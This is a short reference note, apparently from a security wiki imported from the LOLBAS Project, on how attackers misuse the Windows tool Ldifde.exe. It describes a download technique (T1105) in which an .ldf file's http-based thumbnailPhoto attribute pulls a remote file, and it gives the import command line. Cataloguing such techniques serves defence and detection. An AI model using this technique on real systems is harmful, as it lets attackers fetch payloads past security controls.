---
title: "Ldifde.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Ldifde.exe

Creates, modifies, and deletes LDAP directory objects.

## How attackers use it
- **Download** (T1105): Import specified .ldf file into LDAP. If the file contains http-based attrval-spec such as `thumbnailPhoto:< http://example.org/somefile.txt`, the file will be downloaded into IE temp folder.
  `Ldifde -i -f {PATH:.ldf}`

## Normal locations
- `c:\windows\system32\ldifde.exe`
- `c:\windows\syswow64\ldifde.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
